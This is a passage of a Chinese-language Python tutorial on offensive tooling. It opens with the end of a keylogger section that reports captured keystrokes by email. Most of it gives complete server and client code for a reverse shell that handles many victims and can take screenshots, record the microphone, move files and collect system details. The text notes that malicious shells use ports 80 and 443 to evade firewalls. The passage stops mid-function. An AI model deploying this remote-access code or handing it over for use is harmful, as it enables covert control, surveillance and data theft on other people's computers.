60 秒后，当前目录中出现了一个新的文本文件，显示了该时间段内按下的键：

![](img/image-kdfjf32q.png)

让我们打开它：

![](img/image-b5ibwyuf.png)

太棒了！请注意，电子邮件报告方法也有效！只需确保你拥有电子邮件的正确凭据。

## 制作反向 Shell

### 简介

有许多方法可以控制被入侵的系统。一种常见的做法是获得交互式 shell 访问权限，这使你能够尝试完全控制操作系统。然而，大多数基本防火墙会阻止直接远程连接。绕过此限制的方法之一是使用反向 shell。

反向 shell 是一个程序，它执行本地 `cmd.exe`（对于 Windows）或 `bash` / `zsh`（对于类 Unix 系统）命令，并将输出发送到远程机器。使用反向 shell，目标机器会主动连接到攻击者的机器，而攻击者的机器在指定端口上监听传入连接，从而绕过防火墙。

我们将实现的代码的基本思想是，攻击者的机器将不断监听连接。一旦客户端（或目标机器）连接，服务器将向目标机器发送 shell 命令并期望输出结果。

我们不需要安装任何东西，因为主要操作将使用内置的 `socket` 模块。

### 服务器代码

让我们从服务器代码开始：

```python
import socket

SERVER_HOST = "0.0.0.0"
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128  # 128KB max size of messages, feel free to increase
# separator string for sending 2 messages in one go
SEPARATOR = "<sep>"

# create a socket object
s = socket.socket()
```

请注意，我使用了 `0.0.0.0` 作为服务器 IP 地址；这意味着本地机器上的所有 IPv4 地址。你可能想知道为什么我们不直接使用我们的本地 IP 地址、`localhost` 或 `127.0.0.1`？嗯，如果服务器有两个 IP 地址，一个网络上是 `192.168.1.101`，另一个网络上是 `10.0.1.1`，并且服务器监听 `0.0.0.0`，那么它将在两个 IP 上都可访问。

此外，如果你想让服务器在你的私有网络之外可访问，你必须将 `SERVER_HOST` 设置为 `0.0.0.0`，特别是如果你在云上的虚拟机中。

然后我们指定了一些变量并初始化了 TCP 套接字。请注意，我使用了 `5003` 作为 TCP 端口。你可以选择任何高于 1024 的端口；确保它未被使用。你还必须在两端（即服务器和客户端）使用相同的端口。

然而，恶意的反向 shell 通常使用流行的端口 `80`（即 HTTP）或 `443`（即 HTTPS），这将允许它们绕过目标客户端的防火墙限制；随意更改并尝试一下！

现在让我们将刚刚创建的套接字绑定到我们的 IP 地址和端口：

```python
# bind the socket to all IP addresses of this host
s.bind((SERVER_HOST, SERVER_PORT))
```

监听连接：

```python
# make the PORT reusable
# when you run the server multiple times in Linux, Address already in use error will raises
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.listen(5)
print(f"Listening as {SERVER_HOST}:{SERVER_PORT}...")
```

`setsockopt()` 函数设置一个套接字选项。在我们的例子中，我们试图使端口可重用。换句话说，当重新运行相同的脚本时，会引发一个错误，指示地址已被使用。我们使用这一行来防止这种情况，并在新的运行中绑定端口。

现在，如果任何客户端尝试连接到服务器，我们需要接受连接：

```python
# accept any connections attempted
client_socket, client_address = s.accept()
print(f"{client_address[0]}:{client_address[1]} Connected!")
```

`accept()` 函数等待传入连接，并返回一个表示连接的新套接字（`client_socket`）和客户端的地址（IP 和端口）。

只有当用户连接到服务器并监听命令时，才会执行剩余的服务器代码。让我们从接收客户端发送的消息开始，该消息包含客户端的当前工作目录：

```python
# receiving the current working directory of the client
cwd = client_socket.recv(BUFFER_SIZE).decode()
print("[+] Current working directory:", cwd)
```

请注意，我们需要在发送前将消息编码为字节。我们必须使用 `client_socket` 发送消息，而不是服务器套接字。让我们开始主循环，即发送 shell 命令、检索结果并打印它们：

```python
while True:
    # get the command from prompt
    command = input(f"{cwd}$> ")
    if not command.strip():
        # empty command
        continue
    # send the command to the client
    client_socket.send(command.encode())
    if command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break
    # retrieve command results
    output = client_socket.recv(BUFFER_SIZE).decode()
    # split command output and current directory
    results, cwd = output.split(SEPARATOR)
    # print output
    print(results)

# close connection to the client & server connection
client_socket.close()
s.close()
```

在上面的代码中，我们提示服务器用户（即攻击者）他们想要在客户端上执行的命令；我们将该命令发送给客户端，并期望命令的输出打印到控制台。

请注意，我们将输出分为命令结果和当前工作目录。这是因为客户端将在单个发送操作中发送这两条消息。

如果命令是 `exit`，我们跳出循环并关闭连接。

### 客户端代码

现在让我们看看客户端的代码，打开一个新的 `client.py` Python 文件并编写以下内容：

```python
import socket, os, subprocess, sys

SERVER_HOST = sys.argv[1]
SERVER_PORT = 5003
BUFFER_SIZE = 1024 * 128  # 128KB max size of messages, feel free to increase
# separator string for sending 2 messages in one go
SEPARATOR = "<sep>"
```

上面，我们将 `SERVER_HOST` 设置为从命令行参数传递，即服务器机器的 IP 或主机名。如果你在本地网络上，那么你应该知道服务器的私有 IP，可以在 Windows 上使用 `ipconfig` 命令，在 Linux 上使用 `ifconfig` 命令。

请注意，如果你在同一台机器上测试两个代码，你可以将 `SERVER_HOST` 设置为 `127.0.0.1`，这将正常工作。

让我们创建套接字并连接到服务器：

```python
# create the socket object
s = socket.socket()
# connect to the server
s.connect((SERVER_HOST, SERVER_PORT))
```

记住，服务器期望在连接后立即获得客户端的当前工作目录。让我们发送它：

```python
# get the current directory and send it
cwd = os.getcwd()
s.send(cwd.encode())
```

我们使用了 `os` 模块中的 `getcwd()` 函数，它返回当前工作目录。例如，如果你在桌面上执行此代码，它将返回桌面的绝对路径。

进入主循环，我们首先从服务器接收命令，执行它，然后将结果发回。以下是该部分的代码：

```python
while True:
    # receive the command from the server
    command = s.recv(BUFFER_SIZE).decode()
    splited_command = command.split()
    if command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break
    if splited_command[0].lower() == "cd":
        # cd command, change directory
        try:
            os.chdir(' '.join(splited_command[1:]))
        except FileNotFoundError as e:
            # if there is an error, set as the output
            output = str(e)
        else:
            # if operation is successful, empty message
            output = ""
    else:
        # execute the command and retrieve the results
        output = subprocess.getoutput(command)
    # get the current working directory as output
    cwd = os.getcwd()
    # send the results back to the server
    message = f"{output}{SEPARATOR}{cwd}"
    s.send(message.encode())

# close client connection
s.close()
```

首先，我们使用套接字对象上的 `recv()` 方法从服务器接收命令；然后我们检查它是否是 `cd` 命令。如果是，我们使用 `os.chdir()` 函数来更改目录。这样做的原因是 `subprocess.getoutput()` 会生成自己的进程，并且不会更改当前 Python 进程上的目录。

之后，如果不是 `cd` 命令，那么我们使用 `subprocess.getoutput()` 函数来获取执行命令的输出。

最后，我们准备包含命令输出和工作目录的消息，然后发送它。

## 运行代码

好的，我们完成了双方的代码编写。让我们运行它们。首先，你需要运行服务器来监听该端口：

```bash
$ python server.py
```

之后，你在同一台机器上运行客户端代码进行测试，或者在同一网络或互联网上的另一台机器上运行：

```bash
$ python client.py 127.0.0.1
```

我在同一台机器上运行客户端。因此，我传递 `127.0.0.1` 作为服务器 IP 地址。如果你在另一台机器上运行客户端，请确保输入服务器的私有 IP 地址。

如果服务器是远程的且不在同一私有网络上，那么你必须确认端口（在我们的例子中是 `5003`）被允许，并且防火墙没有阻止它。

下面是我启动服务器并实例化新的客户端连接，然后运行演示 `dir` 命令时的屏幕截图：

![](img/image-zhwbcbif.jpg)

这是我在客户端的运行：

![](img/image-7bmg71w6.jpg)

难以置信，不是吗？你可以执行该操作系统中可用的任何 shell 命令。在我的例子中，它是一台 Windows 10 机器。因此，我可以运行 `netstat` 命令来查看该机器上的网络连接，或者运行 `ipconfig` 来查看各种网络详细信息。

在接下来的部分中，我们将构建一个更高级版本的反向 shell，具有以下附加功能：

- 服务器可以同时接受多个客户端。
- 添加自定义命令，例如检索系统和硬件信息、截取屏幕截图、在默认麦克风上录制客户端音频以及下载和上传文件。

## 制作高级反向 Shell

在本部分中，我们将为反向 shell 代码添加更多功能。到目前为止，我们已经设法制作了一个可工作的代码，服务器可以发送任何 Windows 或 Unix 命令，客户端发回该命令的响应或输出。

然而，服务器缺少一个核心功能，即能够同时接收来自多个客户端的连接。

为了稍微扩展代码，我设法彻底重构了代码，以便轻松添加功能。我改变的主要事情是将服务器和客户端表示为 Python 类。

这样，我们确保多个方法使用对象的相同属性，而无需使用全局变量或通过函数参数传递。

这个部分会有很多代码，所以请确保你有足够的耐心来承受它。

以下是服务器代码的主要新功能：

- 服务器现在有自己的小型解释器。使用 `help` 命令，我们将在显示代码时解释它们。
- 我们可以接受来自同一主机或不同主机的多个连接。例如，如果服务器在基于云的 VPS 上，你可以在你的家庭机器上运行一个客户端代码，在另一台机器上运行另一个客户端，服务器将能够在两者之间切换并相应地运行命令。
- 接受客户端连接现在在单独的线程上运行。
- 与客户端一样，服务器可以使用自定义的 `download` 和 `upload` 命令接收或发送文件。

以下是客户端代码的新功能：

- 我们添加了截取当前屏幕截图并将其保存为由远程服务器命名的图像文件的功能，使用新添加的 `screenshot` 命令。
- 使用 `recordmic` 命令，服务器可以指示客户端录制默认麦克风指定的秒数，并将其保存为音频文件。
- 服务器现在可以命令客户端收集所有硬件和系统信息，并使用我们将要构建的自定义 `sysinfo` 命令将它们发回。

在我们开始之前，请确保安装了以下库：

```bash
$ pip install pyautogui sounddevice scipy psutil tabulate gputil
```

### 服务器代码

接下来，打开一个名为 `server.py` 的新 Python 文件，让我们导入必要的库：

```python
import socket, subprocess, re, os, tabulate, tqdm
from threading import Thread

SERVER_HOST = "0.0.0.0"
SERVER_PORT = 5003
BUFFER_SIZE = 1440  # max size of messages, setting to 1440 after experimentation, MTU size
# separator string for sending 2 messages in one go
SEPARATOR = "<sep>"
```

与以前版本相同的导入，我们需要 `tabulate` 模块以表格格式打印，以及 `tqdm` 在发送或接收文件时打印进度条。

让我们初始化 `Server` 类：

```python
class Server:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        # initialize the server socket
        self.server_socket = self.get_server_socket()
        # a dictionary of client addresses and sockets
        self.clients = {}
        # a dictionary mapping each client to their current working directory
        self.clients_cwd = {}
        # the current client that the server is interacting with
        self.current_client = None
```

我们初始化服务器工作所需的一些必要属性：

- `self.host` 和 `self.port` 是我们将使用套接字初始化的服务器的主机和端口。
- `self.clients` 是一个 Python 字典，映射客户端地址及其用于连接的套接字。
- `self.clients_cwd` 是一个 Python 字典，将每个客户端映射到其当前工作目录。
- `self.current_client` 是服务器当前正在交互的客户端套接字。

在构造函数中，我们还调用 `get_server_socket()` 方法并将其分配给 `self.server_socket` 属性。以下是它的作用：

```python
def get_server_socket(self, custom_port=None):
    # create a socket object
    s = socket.socket()
    # bind the socket to all IP addresses of this host
    if custom_port:
        # if a custom port is set, use it instead
        port = custom_port
    else:
        port = self.port
    s.bind((self.host, port))
    # make the PORT reusable, to prevent:
    # when you run the server multiple times in Linux, Address already in use error will raise
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.listen(5)
    print(f"Listening as {SERVER_HOST}:{port}...")
    return s
```

它创建一个套接字，将其绑定到主机和端口，并开始监听。

为了能够接受来自客户端的连接，以下方法执行此操作：

```python
def accept_connection(self):
    while True:
        # accept any connections attempted
        try:
            client_socket, client_address = self.server_socket.accept()
        except OSError as e:
            print("Server socket closed, exiting...")
            break
        print(f"{client_address[0]}:{client_address[1]} Connected!")
        # receiving the current working directory of the client
        cwd = client_socket.recv(BUFFER_SIZE).decode()
        print("[+] Current working directory:", cwd)
        # add the client to the Python dicts
        self.clients[client_address] = client_socket
        self.clients_cwd[client_address] = cwd
```

我们使用 `server_socket.accept()` 来接受来自客户端的传入连接；我们将客户端套接字存储在 `self.clients` 字典中。与之前一样，我们还在连接后从客户端获取当前工作目录，并将其存储在 `self.clients_cwd` 字典中。

上述函数将在单独的线程中运行，以便多个客户端可以同时连接而不会出现问题。以下函数执行此操作：

```python
def accept_connections(self):
    # start a separate thread to accept connections
    self.connection_thread = Thread(target=self.accept_connection)
    # and set it as a daemon thread
    self.connection_thread.daemon = True
    self.connection_thread.start()
```

我们还需要一个函数来关闭所有连接：

```python
def close_connections(self):
    """Close all the client sockets and server socket.
    Used for closing the program"""
    for _, client_socket in self.clients.items():
        client_socket.close()
    self.server_socket.close()
```

接下来，由于我们将在服务器中制作一个自定义解释器，下面的 `start_interpreter()` 方法函数负责此操作：

```python
def start_interpreter(self):
    """Custom interpreter"""
    while True:
        command = input("interpreter $> ")
        if re.search(r"help\w*", command):
            # "help" is detected, print the help
            print("Interpreter usage:")
            print(tabulate.tabulate([["Command", "Usage"],
                                     ["help", "Print this help message"],
                                     ["list", "List all connected users"],
                                     ["use [machine_index]", "Start reverse shell on the specified client, e.g 'use 1' will start the reverse shell on the second connected machine, and 0 for the first one."]]))
            print("=" * 30, "Custom commands inside the reverse shell", "=" * 30)
            print(tabulate.tabulate([["Command", "Usage"],
                                     ["abort", "Remove the client from the connected clients"],
                                     ["exit|quit", "Get back to interpreter without removing the client"],
                                     ["screenshot [path_to_img].png", "Take a screenshot of the main screen and save it as an image file."],
                                     ["recordmic [path_to_audio].wav [number_of_seconds]", "Record the default microphone for number_of_seconds "
                                      "and save it as an audio file in the specified file."
                                      " An example is 'recordmic test.wav 5' will record for 5 "
                                      "seconds and save to test.wav in the current working directory"],
                                     ["download [path_to_file]", "Download the specified file from the client"],
                                     ["upload [path_to_file]", "Upload the specified file from your local machine to the client"]]))
        elif re.search(r"list\w*", command):
            # list all the connected clients
            connected_clients = []
            for index, ((client_host, client_port), cwd) in enumerate(self.clients_cwd.items()):
                connected_clients.append([index, client_host, client_port, cwd])
            # print the connected clients in tabular form
            print(tabulate.tabulate(connected_clients, headers=["Index", "Address", "Port", "CWD"]))
        elif (match := re.search(r"use\s*(\w*)", command)):
            try:
                # get the index passed to the command
                client_index = int(match.group(1))
            except ValueError:
                # there is no digit after the use command
                print("Please insert the index of the client, a number.")
                continue
            else:
                try:
                    self.current_client = list(self.clients)[client_index]
                except IndexError:
                    print(f"Please insert a valid index, maximum is {len(self.clients)}.")
                    continue
            else:
                # start the reverse shell as self.current_client is set
                self.start_reverse_shell()
        elif command.lower() in ["exit", "quit"]:
            # exit out of the interpreter if exit|quit are passed
            break
        elif command == "":
            # do nothing if command is empty (i.e a new line)
            pass
        else:
            print("Unavailable command:", command)
    self.close_connections()
```

该方法的主要代码在 `while` 循环中。我们从用户那里获取命令，并使用 `re.search()` 方法解析它。

请注意，我们使用了 Python 3.8 版本中首次引入的海象运算符。因此，请确保你拥有该版本或更高版本。

在海象运算符行中，我们搜索 `use` 命令及其后面的内容。如果匹配，将创建一个名为 `match` 的新变量，其中包含 `re.search()` 方法的匹配对象。

以下是我们制作的自定义命令：

- `help`：我们只需打印上面显示的帮助消息。
- `list`：我们使用此命令列出所有连接的客户端。
- `use`：我们在指定的客户端上启动反向 shell。例如，`use 0` 在 `list` 命令中显示的第一个连接的客户端上启动反向 shell。我们将实现以下内容。
- `exit` 或 `quit`：当传递这些命令之一时，我们退出程序。
- `abort`：如果未检测到上述任何命令，我们只需忽略它并打印不可用命令通知。

现在让我们在 `start()` 方法中使用 `accept_connections()` 和 `start_interpreter()`，我们将在类外部使用该方法：

```python
def start(self):
    """Method responsible for starting the server:
    Accepting client connections and starting the main interpreter"""
    self.accept_connections()
    self.start_interpreter()
```

现在，当在解释器中传递 `use` 命令时，我们必须在该指定客户端上启动反向 shell。以下方法运行该操作：

```python
def start_reverse_shell(self):
    # get the current working directory from the current client
    cwd = self.clients_cwd[self.current_client]
    # get the socket too
    client_socket = self.clients[self.current_client]
    while True:
        # get the command from prompt
        command = input(f"{cwd}$> ")
        if not command.strip():
            # empty command
            continue
```

我们首先从字典中获取当前工作目录和此客户端套接字。之后，我们进入反向 shell 循环并获取要在客户端上执行的命令。

此方法中会有很多 `if` 和 `elif` 语句。第一个是针对空命令的；在这种情况下，我们继续循环。

接下来，我们处理本地命令（即在服务器上执行而不是在客户端上执行的命令）：

```python
        if (match := re.search(r"local\s*(.*)", command)):
            local_command = match.group(1)
            if (cd_match := re.search(r"cd\s*(.*)", local_command)):
                # if it's a 'cd' command, change directory instead of using subprocess.getoutput
                cd_path = cd_match.group(1)
                if cd_path:
                    os.chdir(cd_path)
            else:
                local_output = subprocess.getoutput(local_command)
                print(local_output)
            # if it's a local command (i.e starts with local), do not send it to the client
            continue
        # send the command to the client
        client_socket.sendall(command.encode())
```

本地命令很有用，特别是当我们想从服务器向客户端发送文件时。我们需要使用本地命令，例如基于 Unix 系统的 `ls` 和 `pwd` 或 Windows 上的 `dir`，以查看服务器中的当前文件和文件夹，而无需打开新的终端/cmd 窗口。

例如，如果服务器在 Linux 系统上，`local ls` 将在此系统上执行 `ls` 命令，因此不会向客户端发送任何内容。这解释了在向客户端发送命令之前的最后一个 `continue` 语句。

接下来，我们处理 `exit` 或 `quit` 和 `abort` 命令：

```python
        if command.lower() in ["exit", "quit"]:
            # if the command is exit, just break out of the loop
            break
        elif command.lower() == "abort":
            # if the command is abort, remove the client from the dicts & exit
            del self.clients[self.current_client]
            del self.clients_cwd[self.current_client]
            break
```

对于 `exit` 或 `quit` 命令，我们只需退出此客户端的反向 shell 并返回到解释器。然而，对于 `abort` 命令，我们完全删除客户端，因此在客户端机器上重新运行 `client.py` 代码之前，将无法再次获得连接。

接下来，我们处理 `download` 和 `upload` 功能：

```python
        elif (match := re.search(r"download\s*(.*)", command)):
            # receive the file
            self.receive_file()
        elif (match := re.search(r"upload\s*(.*)", command)):
            # send the specified file if it exists
            filename = match.group(1)
            if not os.path.isfile(filename):
                print(f"The file {filename} does not exist in the local machine.")
            else:
                self.send_file(filename)
```

如果传递了 `download` 命令，我们使用我们即将定义的 `receive_file()` 方法，该方法下载文件。

如果传递了 `upload` 命令，我们从命令中获取文件名，如果它存在于服务器机器上，则发送它。

最后，我们从客户端获取执行命令的输出并将其打印在控制台中：

```python
        # retrieve command results
        output = self.receive_all_data(client_socket, BUFFER_SIZE).decode()
        # split command output and current directory
        results, cwd = output.split(SEPARATOR)
        # update the cwd
        self.clients_cwd[self.current_client] = cwd
        # print output
        print(results)
    self.current_client = None
```

`receive_all_data()` 方法只是重复调用 `socket.recv()` 函数：

```python
def receive_all_data(self, socket, buffer_size):
    """Function responsible for calling socket.recv()
    repeatedly until no data is to be received"""
    data = b""
    while True:
        output = socket.recv(buffer_size)
        data += output
        if not output or len(output) < buffer_size:
            break
    return data
```

现在对于剩余的代码，我们仍然只有 `receive_file()` 和 `send_file()` 方法，它们分别负责从客户端下载和上传文件：

```python
def receive_file(self, port=5002):
    # make another server socket with a custom port
    s = self.get_server_socket(custom_port=port)
    # accept client connections
    client_socket, client_address = s.accept()
    print(f"{client_address} connected.")
    # receive the file
    Server._receive_file(client_socket)

def send_file(self, filename, port=5002):
    # make another server socket with a custom port
    s = self.get_server_socket(custom_port=port)
    # accept client connections
    client_socket, client_address = s.accept()
    print(f"{client_address} connected.")
    # receive the file
    Server._send_file(client_socket, filename)
```

我们创建另一个套接字（并期望客户端代码也这样做）用于文件传输，使用自定义端口（必须不同于连接端口 `5003`），例如 `5002`。

接受连接后，我们调用 `_receive_file()` 和 `_send_file()` 类函数进行传输。以下是 `_receive_file()`：

```python
@classmethod
def _receive_file(cls, s: socket.socket, buffer_size=4096):
    # receive the file infos using socket
    received = s.recv(buffer_size).decode()
    filename, filesize = received.split(SEPARATOR)
    # remove absolute path if there is
    filename = os.path.basename(filename)
    # convert to integer
    filesize = int(filesize)
    # start receiving the file from the socket
    # and writing to the file stream
    progress = tqdm.tqdm(range(filesize), f"Receiving {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    with open(filename, "wb") as f:
        while True:
            # read 1024 bytes from the socket (receive)
            bytes_read = s.recv(buffer_size)
            if not bytes_read:
                # nothing is received
                # file transmitting is done
                break
            # write to the file the bytes we just received
            f.write(bytes_read)
            # update the progress bar
            progress.update(len(bytes_read))
    # close the socket
    s.close()
```

我们接收文件的名称和大小，然后从套接字读取文件并写入文件；我们还使用 `tqdm` 打印漂亮的进度条。

对于 `_send_file()`，则相反；从文件读取并通过套接字发送：

```python
@classmethod
def _send_file(cls, s: socket.socket, filename, buffer_size=4096):
    # get the file size
    filesize = os.path.getsize(filename)
    # send the filename and filesize
    s.send(f"{filename}{SEPARATOR}{filesize}".encode())
    # start sending the file
    progress = tqdm.tqdm(range(filesize), f"Sending {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    with open(filename, "rb") as f:
        while True:
            # read the bytes from the file
            bytes_read = f.read(buffer_size)
            if not bytes_read:
                # file transmitting is done
                break
            # we use sendall to assure transimission in
            # busy networks
            s.sendall(bytes_read)
            # update the progress bar
            progress.update(len(bytes_read))
    # close the socket
    s.close()
```

太棒了！最后，让我们实例化这个类并调用 `start()` 方法：

```python
if __name__ == "__main__":
    server = Server(SERVER_HOST, SERVER_PORT)
    server.start()
```

好了！我们完成了服务器代码。现在让我们深入研究客户端代码，它稍微复杂一些。

### 客户端代码

我们在客户端没有解释器，但我们有自定义函数来更改目录、截取屏幕截图、录制音频以及提取系统和硬件信息。因此，代码将比服务器稍长一些。

好的，让我们从 `client.py` 开始：

```python
import socket, os, subprocess, sys, re, platform, tqdm
from datetime import datetime
try:
    import pyautogui
except KeyError:
    # for some machine that do not have display (i.e cloud Linux machines)
    # simply do not import
    pyautogui_imported = False
else:
    pyautogui_imported = True
import sounddevice as sd
from tabulate import tabulate
from scipy.io import wavfile
import psutil, GPUtil

SERVER_HOST = sys.argv[1]
SERVER_PORT = 5003
BUFFER_SIZE = 1440  # max size of messages, setting to 1440 after experimentation, MTU size
# separator string for sending 2 messages in one go
SEPARATOR = "<sep>"
```

这次，我们需要更多的库：

- `platform`：用于获取系统信息。
- `pyautogui`：用于截取屏幕截图。
- `sounddevice`：用于录制默认麦克风。
- `scipy.io.wavfile`：用于将录制的音频保存为 WAV 文件。
- `tabulate`：用于以表格格式打印。
- `psutil`：用于获取更多系统和硬件信息。
- `GPUtil`：用于获取 GPU 信息（如果可用）。

现在让我们从 `Client` 类开始：

```python
class Client:
    def __init__(self, host, port, verbose=False):
        self.host = host
        self.port = port
        self.verbose = verbose
        # connect to the server
        self.socket = self.connect_to_server()
        # the current working directory
        self.cwd = None
```

除了使用 `connect_to_server()` 方法实例化客户端套接字连接到服务器外，这里没有什么重要的：

```python
def connect_to_server(self, custom_port=None):
    # create the socket object
    s = socket.socket()
    # connect to the server
    if custom_port:
        port = custom_port
    else:
        port = self.port
    if self.verbose:
        print(f"Connecting to {self.host}:{port}")
    s.connect((self.host, port))
    if self.verbose:
        print("Connected.")
    return s
```

接下来，让我们制作在类外部调用的核心函数：

```python
def start(self):
    # get the current directory
    self.cwd = os.getcwd()
    self.socket.send(self.cwd.encode())
    while True:
        # receive the command from the server
        command = self.socket.recv(BUFFER_SIZE).decode()
        # execute the command
        output = self.handle_command(command)
        if output == "abort":
            # break out of the loop if "abort" command is executed
            break
        elif output in ["exit", "quit"]:
            continue
        # get the current working directory as output
        self.cwd = os.getcwd()
        # send the results back to the server
        message = f"{output}{SEPARATOR}{self.cwd}"
        self.socket.sendall(message.encode())
    # close client connection
    self.socket.close()
```

获取当前工作目录并将其发送到服务器后，我们进入循环，该循环接收从服务器发送的命令，相应地处理命令并发送回结果。

### 处理自定义命令

我们使用 `handle_command()` 方法处理命令：

```python
def handle_command(self, command):
    if self.verbose:
        print(f"Executing command: {command}")
    if command.lower() in ["exit", "quit"]:
        output = "exit"
    elif command.lower() == "abort":
        output = "abort"
```

首先，我们检查 `exit` 或 `quit`，以及 `abort` 命令。以下是需要处理的自定义命令：

- `help` 和 `list`：将不执行任何操作，因为服务器将处理这些命令。
- `use`：与上面相同。
- `cd`：更改客户端的当前工作目录。
- `screenshot`：截取屏幕截图并将其保存到文件。
- `recordmic`：使用给定的秒数录制默认麦克风，并将其保存为 WAV 文件。
- `download`：下载指定的文件。
- `upload`：上传指定的文件。
- `sysinfo`：使用 `get_sys_hardware_info()` 提取系统和硬件信息，并将它们发送到服务器。

接下来，我们检查它是否是 `cd` 命令，因为我们对此有特殊处理：

```python
    elif (match := re.search(r"cd\s*(.*)", command)):
        output = self.change_directory(match.group(1))
```

我们使用 `change_directory()` 方法命令（我们接下来将定义），该命令更改客户端的当前工作目录。

接下来，我们解析 `screenshot` 命令：

```python
    elif (match := re.search(r"screenshot\s*(\w*)", command)):
        # if pyautogui is imported, take a screenshot & save it to a file
        if pyautogui_imported:
            output = self.take_screenshot(match.group(1))
        else:
            output = "Display is not supported in this machine."
```

我们检查 `pyautogui` 模块是否已成功导入。如果是，我们调用 `take_screenshot()` 方法来截取屏幕截图并将其保存为图像文件。

接下来，解析 `recordmic` 命令：

```python
    elif (match := re.search(r"recordmic\s*([a-zA-Z0-9]*)(\.[a-zA-Z]*)\s*(\d*)", command)):
        # record the default mic
        audio_filename = match.group(1) + match.group(2)
        try:
            seconds = int(match.group(3))
        except ValueError:
            # seconds are not passed, going for 5 seconds as default
            seconds = 5
        output = self.record_audio(audio_filename, seconds=seconds)
```

我们从 `recordmic` 命令中解析两个主要参数：要保存的音频文件名和秒数。如果未传递秒数，我们使用 5 秒作为默认值。最后，我们调用 `record_audio()` 方法来录制默认麦克风并将其保存为 WAV 文件。

接下来，解析 `download` 和 `upload` 命令，与服务器代码类似：

```python
    elif (match := re.search(r"download\s*(.*)", command)):
        # get the filename & send it if it exists
        filename = match.group(1)
        if os.path.isfile(filename):
            output = f"The file {filename} is sent."
            self.send_file(filename)
        else:
            output = f"The file {filename} does not exist"
    elif (match := re.search(r"upload\s*(.*)", command)):
        # receive the file
        filename = match.group(1)
        output = f"The file {filename} is received."
        self.receive_file()
```

这里与服务器代码非常相似。

解析 `sysinfo` 命令：

```python
    elif (match := re.search(r"sysinfo.*", command)):
        # extract system & hardware information
        output = Client.get_sys_hardware_info()
```

最后，如果未检测到任何自定义命令，我们运行 `subprocess` 模块中的 `getoutput()` 函数在默认 shell 中运行命令并返回 `output` 变量：

```python
    else:
        # execute the command and retrieve the results
        output = subprocess.getoutput(command)
    return output
```

现在我们完成了 `handle_command()` 方法，让我们定义被调用的函数。从 `change_directory()` 开始：

```python
def change_directory(self, path):
    if not path:
        # path is empty, simply do nothing
        return ""
    try:
        os.chdir(path)
    except FileNotFoundError as e:
        # if there is an error, set as the output
        output = str(e)
    else:
        # if operation is successful, empty message
        output = ""
    return output
```

此函数使用 `os.chdir()` 方法更改当前工作目录。如果是空路径，我们什么都不做。

### 截取屏幕截图

接下来，`take_screenshot()` 方法：

```python
def take_screenshot(self, output_path):
    # take a screenshot using pyautogui
    img = pyautogui.screenshot()
    if not output_path.endswith(".png"):
        output_path += ".png"
    # save it as PNG
    img.save(output_path)
    output = f"Image saved to {output_path}"
    if self.verbose:
        print(output)
    return output
```

我们使用 `pyautogui` 库中的 `screenshot()` 函数，该函数返回一个 PIL 图像；我们可以使用 `save()` 方法将其保存为 PNG 格式。

### 录制音频

接下来，`record_audio()` 方法：

```python
def record_audio(self, filename, sample_rate=16000, seconds=3):
    # record audio for `seconds`
    if not filename.endswith(".wav"):
        filename += ".wav"
    myrecording = sd.rec(int(seconds * sample_rate), samplerate=sample_rate, channels=2)
    sd.wait()  # Wait until recording is finished
    wavfile.write(filename, sample_rate, myrecording)  # Save as WAV file
    output = f"Audio saved to {filename}"
    if self.verbose:
        print(output)
    return output
```

我们录制麦克风指定的秒数，并使用默认采样率 16000（你可以根据需要更改，较高的采样率质量更好但占用空间更大，反之亦然）。然后我们使用 Scipy 中的 `wavfile` 模块将其保存为 WAV 文件。

### 下载和上传文件

接下来，`receive_file()` 和 `send_file()` 方法：

```python
def receive_file(self, port=5002):
    # connect to the server using another port
    s = self.connect_to_server(custom_port=port)
    # receive the actual file
    Client._receive_file(s, verbose=self.verbose)

def send_file(self, filename, port=5002):
    # connect to the server using another port
    s = self.connect_to_server(custom_port=port)
    # send the actual file
    Client._send_file(s, filename, verbose=self.verbose)
```

这次与服务器略有不同；我们改为使用自定义端口连接到服务器，并获取一个新的套接字用于文件传输。之后，我们使用相同的 `_receive_file()` 和 `_send_file()` 类函数：

```python
@classmethod
def _receive_file(cls, s: socket.socket, buffer_size=4096, verbose=False):
    # receive the file infos using socket
    received = s.recv(buffer_size).decode()
    filename, filesize = received.split(SEPARATOR)
    # remove absolute path if there is
    filename = os.path.basename(filename)
    # convert to integer
    filesize = int(filesize)
    # start receiving the file from the socket
    # and writing to the file stream
    if verbose:
        progress = tqdm.tqdm(range(filesize), f"Receiving {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    else:
        progress = None
    with open(filename, "wb") as f:
        while True:
            # read 1024 bytes from the socket (receive)
            bytes_read = s.recv(buffer_size)
            if not bytes_read:
                # nothing is received
                # file transmitting is done
                break
            # write to the file the bytes we just received
            f.write(bytes_read)
            if verbose:
                # update the progress bar
                progress.update(len(bytes_read))
    # close the socket
    s.close()

@classmethod
def _send_file(cls, s: socket.socket, filename, buffer_size=4096, verbose=False):
    # get the file size
    filesize = os.path.getsize(filename)
    # send the filename and filesize
    s.send(f"{filename}{SEPARATOR}{filesize}".encode())
    # start sending the file
    if verbose:
        progress = tqdm.tqdm(range(filesize), f"Sending {filename}", unit="B", unit_scale=True, unit_divisor=1024)
    else:
        progress = None
    with open(filename, "rb") as f:
        while True:
            # read the bytes from the file
            bytes_read = f.read(buffer_size)
            if not bytes_read:
                # file transmitting is done
                break
            # we use sendall to assure transimission in
            # busy networks
            s.sendall(bytes_read)
            if verbose:
                # update the progress bar
                progress.update(len(bytes_read))
    # close the socket
    s.close()
```

### 提取系统和硬件信息

最后，一个非常长的函数来提取系统和硬件信息。你猜对了；它是 `get_sys_hardware_info()` 函数：

```python
@classmethod
def get_sys_hardware_info(cls):
    def get_size(bytes, suffix="B"):
        """
        Scale bytes to its proper format
        e.g:
            1253656 => '1.20MB'
            1253656678 => '1.17GB'
        """
        factor = 1024
        for unit in ["", "K", "M", "G", "T", "P"]:
            if bytes < factor:
                return f"{bytes:.2f}{unit}{suffix}"
            bytes /= factor

    output = ""
    output += "=" * 40 + "System Information" + "=" * 40 + "\n"
